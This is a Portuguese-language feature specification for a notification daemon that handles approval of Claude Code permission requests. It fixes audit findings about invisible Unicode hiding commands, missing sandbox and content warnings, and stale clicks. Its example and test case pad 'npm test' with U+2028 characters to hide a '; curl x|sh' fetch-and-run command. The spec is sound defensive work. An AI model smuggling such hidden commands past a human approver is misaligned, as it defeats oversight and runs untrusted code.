# Aprovação sem ocultos Specification

**Approved**: 2026-11-22 - user: "spec approved, lets go to the tasks step"

## Problem Statement

A auditoria de segurança de 2026-11-22 achou três caminhos em que um pedido é aprovado sem que o usuário veja o que aprovou. Os separadores de linha Unicode (U+2028, U+2029) e outros caracteres invisíveis passam pelos escapes de AD-006, então a parte perigosa de um comando pode ficar fora da vista. A notificação esconde campos que mudam o risco: `dangerouslyDisableSandbox` do Bash e o conteúdo de Edit e Write. E um clique antigo guardado na fila `early` pode aprovar um pedido novo quando o servidor de notificações reinicia e reusa ids.

## Goals

- [ ] Nenhum caractere invisível, de formato ou de quebra de linha chega cru ao texto que decide a aprovação.
- [ ] Todo campo de Bash, Edit e Write que muda o risco do pedido aparece na notificação.
- [ ] Nenhum pedido é resolvido por um clique feito antes de a sua notificação existir.

## Out of Scope

| Feature | Reason |
| ------- | ------ |
| Copiar `cwd` com caracteres de controle para o clipboard (achado #4) | Risco baixo; o usuário limitou o escopo aos achados 1 a 3 |
| Restringir e tornar não bloqueante a leitura de `transcript_path` (achado #5) | Idem; exige o token |
| Arquivo temporário do `settings.json` com modo 0644 e nome fixo (achado #6) | Idem |
| Aspas no caminho do binário em `settings.json` e na unit systemd (achado #7) | Idem; o caminho é escolhido pelo próprio usuário |
| Permissões do `events.jsonl` (`0600`) e rotação do log | Adiado na endurecimento-aprovacao; continua adiado |
| Sequências ANSI na saída de `sentinel status` | Idem |
| Escapes nas notificações de status (`Stop`, `Notification`) | Idem; não decidem aprovação |
| Mostrar `old_string` do Edit ou um diff | AD-009 mostra só o novo conteúdo |
| Mostrar outros campos do Bash (`description`, `timeout`, `run_in_background`) | Não mudam o que o comando faz |
| Defesa contra processos do próprio usuário fora do D-Bus | Mesmo uid já tem acesso total; fora do modelo de ameaça |

---

## Assumptions & Open Questions

| Assumption / decision | Chosen default | Rationale | Confirmed? |
| --------------------- | -------------- | --------- | ---------- |
| Escopo | Achados 1 a 3 da auditoria de 2026-11-22 | Usuário: "1–3 (Recommended)" | y |
| Conteúdo de Edit/Write | Linha `Novo conteúdo: <trecho>` com os escapes e o corte de AD-006; botões mantidos | Usuário: "Show content excerpt (Recommended)" (AD-009) | y |
| `dangerouslyDisableSandbox` | Linha `⚠ fora do sandbox`; "Aprovar" e "Negar" mantidos; "Sempre permitir" some | Usuário: "Warning line, keep buttons (Recommended)" (AD-010) | y |
| Quais caracteres viram escape | Além de SEC-06 a SEC-08: todo caractere das categorias Unicode Cf, Zl e Zp; todo Zs que não é U+0020; U+034F, U+115F, U+1160, U+3164, U+FFA0, U+FE00–U+FE0F e U+E0100–U+E01EF | Por categoria cobre também caracteres que a lista atual esquece (U+061C, U+00AD, tags U+E0000–U+E007F); a lista extra cobre invisíveis de outras categorias | n |
| Versão da tabela Unicode | Unicode 16.0 | Versão estável atual; uma tabela fixa dá o mesmo resultado em todo build | n |
| Formato do escape fora do BMP | `\u{xxxxx}` com 5 ou 6 dígitos hexadecimais minúsculos, sem zeros à esquerda além de 4 dígitos | Estende o `\u{xxxx}` de SEC-08 | n |
| Emoji com ZWJ (U+200D) | Continua virando `\u{200d}` (já é assim em SEC-08) | Um emoji num comando é raro; mostrar o caractere vale mais que o desenho | n |
| Valor de `dangerouslyDisableSandbox` que liga o aviso | Qualquer valor que não seja ausente, `null` ou `false` | Um valor estranho (`"true"`, `1`) não pode esconder o aviso | n |
| `new_string`/`content` ausente ou não-string | O assunto vira o JSON compacto do `tool_input` inteiro, sem linha de conteúdo | Segue SEC-11: o que não tem forma conhecida aparece inteiro | n |
| Conteúdo vazio | Linha `Novo conteúdo: (vazio)` | Distingue "vazio" de "não mostrado" | n |
| Servidor de notificações troca de dono com pedidos à espera | Pedidos cuja notificação já foi mostrada respondem `{ "decision": null }` na hora, e o Claude Code mostra o próprio diálogo | A notificação sumiu com o servidor antigo; esperar o timeout só atrasa o usuário. É o mesmo efeito de fechar a notificação (RF-13) | n |
| Validade de um clique na fila `early` | 5 segundos | A ligação acontece milissegundos depois do `Notify`; 5 s cobre um sistema lento sem guardar cliques velhos | n |
| `Notify` respondido pelo servidor antigo depois da troca de dono | Aceita a janela: o pedido liga a um id que ninguém clica e termina por timeout | A janela é de milissegundos; tratar exigiria marcar cada id com o dono | n |

**Open questions:** none - all resolved or logged above.

---

## User Stories

### P1: Todo caractere invisível aparece ⭐ MVP

**User Story**: Como usuário que aprova pela notificação, quero que nenhum caractere invisível ou de quebra de linha passe cru, para que a parte perigosa de um comando não fique fora da vista.

**Why P1**: Achado #1 (Medium). Hoje `npm test` + 20 × U+2028 + `; curl x|sh` mostra só `Bash: npm test` no banner, e o Bash executa o resto.

**Acceptance Criteria**:

1. WHEN o assunto contém U+2028 ou U+2029 THEN o corpo da notificação de permissão SHALL mostrá-lo como `\u{2028}` ou `\u{2029}` (VIS-01).
2. WHEN o assunto contém um caractere da categoria Unicode Cf (Unicode 16.0) THEN o corpo SHALL mostrá-lo como `\u{` + código hexadecimal minúsculo com pelo menos 4 dígitos + `}` (VIS-02).
3. WHEN o assunto contém um caractere da categoria Zs que não é U+0020 THEN o corpo SHALL mostrá-lo como `\u{xxxx}` (VIS-03).
4. WHEN o assunto contém U+034F, U+115F, U+1160, U+3164, U+FFA0, um caractere de U+FE00–U+FE0F ou de U+E0100–U+E01EF THEN o corpo SHALL mostrá-lo como `\u{` + código hexadecimal minúsculo + `}` (VIS-04).
5. The daemon SHALL contar cada sequência de escape de VIS-01 a VIS-04 pelo número de caracteres que ela ocupa no limite de 200 e no corte de AD-006, sem nunca partir uma sequência (VIS-05).
6. The daemon SHALL aplicar os escapes de VIS-01 a VIS-04 também à regra de "Sempre permitir" e ao título da notificação de permissão (VIS-06).
7. WHEN o assunto contém só ASCII imprimível e espaços U+0020 THEN o corpo SHALL mostrá-lo sem nenhuma sequência de escape (VIS-07).

**Independent Test**: Pedido Bash com `npm test` + U+2028 + `; curl x|sh`; o corpo mostra `Bash: npm test\u{2028}; curl x|sh` numa linha só.

---

### P1: A notificação mostra o que muda o risco

**User Story**: Como usuário, quero ver o conteúdo que Edit e Write vão gravar e saber quando um comando roda fora do sandbox, para não aprovar às cegas.

**Why P1**: Achado #2 (Medium). Hoje um Write mostra só o caminho, e um Bash fora do sandbox parece igual a um dentro.

**Acceptance Criteria**:

1. WHEN o pedido é de Write com `content` string THEN o corpo SHALL ter, logo depois da linha `Write: <caminho>`, a linha `Novo conteúdo: <trecho>`, onde `<trecho>` é `content` com os escapes de SEC-06 a SEC-08 e VIS-01 a VIS-04 e o corte de AD-006 (VIS-08).
2. WHEN o pedido é de Edit com `new_string` string THEN o corpo SHALL ter, logo depois da linha `Edit: <caminho>`, a linha `Novo conteúdo: <trecho>` com `new_string` tratado como em VIS-08 (VIS-09).
3. WHEN `content` (Write) ou `new_string` (Edit) é a string vazia THEN a linha SHALL ser `Novo conteúdo: (vazio)` (VIS-10).
4. IF o pedido é de Write sem `content` string, ou de Edit sem `new_string` string THEN o assunto SHALL ser o JSON compacto do `tool_input` inteiro e o corpo SHALL não ter a linha `Novo conteúdo:` (VIS-11).
5. WHEN o pedido é de Bash e `dangerouslyDisableSandbox` existe com valor diferente de `null` e `false` THEN o corpo SHALL ter, logo depois da linha `Bash: <comando>`, a linha `⚠ fora do sandbox` (VIS-12).
6. WHEN o pedido é de Bash com o aviso de VIS-12 THEN a notificação SHALL ter só os botões "Aprovar" e "Negar", sem a linha `Sempre permitir:` (VIS-13).
7. WHEN o pedido é de Bash sem `dangerouslyDisableSandbox`, ou com ele `null` ou `false` THEN o corpo e os botões SHALL seguir SEC-15 a SEC-17 sem mudança (VIS-14).
8. The daemon SHALL escapar `&`, `<` e `>` das linhas `Novo conteúdo:` e `⚠ fora do sandbox` depois dos escapes e do corte, como em SEC-14 (VIS-15).

**Independent Test**: Pedido Write com `content` de 300 caracteres em várias linhas: o corpo tem `Write: <caminho>` e `Novo conteúdo:` com início, "…" e fim, `\n` visível. Pedido Bash com `dangerouslyDisableSandbox: true` e uma sugestão `allow`: corpo com `⚠ fora do sandbox`, só "Aprovar" e "Negar".

---

### P2: Clique antigo não aprova pedido novo

**User Story**: Como usuário cujo servidor de notificações às vezes reinicia, quero que um clique feito numa notificação antiga nunca resolva um pedido novo.

**Why P2**: Achado #3 (Low/Medium). Exige reinício do servidor e colisão de id, mas o resultado é uma aprovação sem clique.

**Acceptance Criteria**:

1. WHEN o nome `org.freedesktop.Notifications` muda de dono (inclusive para nenhum dono) THEN o daemon SHALL descartar todos os cliques guardados na fila `early` (VIS-16).
2. WHEN o nome muda de dono THEN todo pedido pendente cuja notificação já foi mostrada SHALL responder `{ "decision": null }` e ser registrado no log com `source` `closed` (VIS-17).
3. WHEN o nome muda de dono THEN o daemon SHALL esquecer o id da notificação de status de cada sessão, e o próximo evento de status SHALL mostrar uma notificação nova sem `replaces_id` (VIS-18).
4. IF um clique da fila `early` tem mais de 5 segundos quando o daemon liga a notificação ao pedido THEN o daemon SHALL descartá-lo, e o pedido SHALL continuar pendente (VIS-19).
5. WHEN um clique da fila `early` tem 5 segundos ou menos quando o daemon liga a notificação ao pedido THEN o pedido SHALL ser resolvido por esse clique, como hoje (VIS-20).

**Independent Test**: No barramento privado de `tests/daemon_bin.rs`, o servidor falso recebe "Aprovar" para um id ainda não ligado, solta o nome e um novo servidor falso assume reusando ids desde 1; o próximo pedido que recebe o mesmo id continua pendente.

---

## Edge Cases

- WHEN um escape de VIS-01 a VIS-04 fica na fronteira do corte de AD-006 THEN o corte SHALL deixar a sequência inteira de um lado ou fora, nunca partida (VIS-21).
- WHEN o pedido de Edit tem `new_string` e `replace_all` THEN o corpo SHALL seguir VIS-09 sem mostrar `replace_all` (VIS-22).
- IF o nome muda de dono antes de o `Notify` de um pedido responder THEN o pedido SHALL seguir esperando seu `Notify` e não ser respondido por VIS-17 (VIS-23).

### Implicit-requirement dimensions

| Dimension | Cobertura |
| --------- | --------- |
| Input validation & bounds | Escapes VIS-01 a VIS-07; corte VIS-05, VIS-21; campos ausentes ou vazios VIS-10, VIS-11 |
| Failure / partial-failure states | Servidor de notificações troca de dono VIS-16 a VIS-18, VIS-23 |
| Concurrency / ordering | Clique antes da ligação VIS-19, VIS-20; `Notify` atravessando a troca VIS-23 e Assumptions |
| Data lifecycle / expiry | Clique `early` expira em 5 s (VIS-19) |
| State-transition integrity | Pedido só sai de pendente por clique na própria notificação (VIS-16, VIS-19) |
| Observability | Pedido respondido pela troca de dono é registrado com `source` `closed` (VIS-17) |
| remaining dimensions | N/A for this scope |

---

## Requirement Traceability

| Requirement ID | Story | Phase | Status |
| -------------- | ----- | ----- | ------ |
| VIS-01 | P1: Todo caractere invisível aparece | T1 | Done |
| VIS-02 | P1: Todo caractere invisível aparece | T1 | Done |
| VIS-03 | P1: Todo caractere invisível aparece | T1 | Done |
| VIS-04 | P1: Todo caractere invisível aparece | T1 | Done |
| VIS-05 | P1: Todo caractere invisível aparece | T2 | In Tasks |
| VIS-06 | P1: Todo caractere invisível aparece | T2 | In Tasks |
| VIS-07 | P1: Todo caractere invisível aparece | T1 | Done |
| VIS-08 | P1: Mostra o que muda o risco | T3 | In Tasks |
| VIS-09 | P1: Mostra o que muda o risco | T3 | In Tasks |
| VIS-10 | P1: Mostra o que muda o risco | T3 | In Tasks |
| VIS-11 | P1: Mostra o que muda o risco | T3 | In Tasks |
| VIS-12 | P1: Mostra o que muda o risco | T4 | In Tasks |
| VIS-13 | P1: Mostra o que muda o risco | T4 | In Tasks |
| VIS-14 | P1: Mostra o que muda o risco | T4 | In Tasks |
| VIS-15 | P1: Mostra o que muda o risco | T4 | In Tasks |
| VIS-16 | P2: Clique antigo não aprova | T8 | In Tasks |
| VIS-17 | P2: Clique antigo não aprova | T7 | In Tasks |
| VIS-18 | P2: Clique antigo não aprova | T7 | In Tasks |
| VIS-19 | P2: Clique antigo não aprova | T5 | In Tasks |
| VIS-20 | P2: Clique antigo não aprova | T5 | In Tasks |
| VIS-21 | Edge cases | T2 | In Tasks |
| VIS-22 | Edge cases | T3 | In Tasks |
| VIS-23 | Edge cases | T7 | In Tasks |

**Coverage:** 23 total, 23 mapped to tasks (T1–T8).

---

## Differences from the source

A fonte é a spec aprovada `endurecimento-aprovacao`. Desvios aprovados:

| Source shows | Product shows | Confirmed |
| ------------ | ------------- | --------- |
| SEC-05 a SEC-11: Edit e Write mostram só `file_path` | Também a linha `Novo conteúdo:` com o trecho | y - AD-009 |
| SEC-15/SEC-17: "Sempre permitir" aparece sempre que há regra que cabe | Some quando o Bash desliga o sandbox | y - AD-010 |

## Sources

- Auditoria de segurança da conversa de 2026-11-22, achados #1 a #3 - define o escopo.
- `.specs/features/endurecimento-aprovacao/spec.md` (aprovada em 2026-11-20) - SEC-06 a SEC-18, que esta spec estende.
- Pedido do usuário em 2026-11-22: "write them up as a new spec"; escopo: "1–3 (Recommended)".

---

## Success Criteria

- [ ] Nenhum caractere de categoria Cc, Cf, Zl ou Zp chega cru ao corpo, à regra ou ao título de uma notificação de permissão.
- [ ] Toda aprovação de Write/Edit pela notificação mostra o novo conteúdo; toda aprovação de Bash fora do sandbox mostra o aviso.
- [ ] Num servidor de notificações que reinicia e reusa ids, nenhum pedido é resolvido sem um clique na própria notificação.
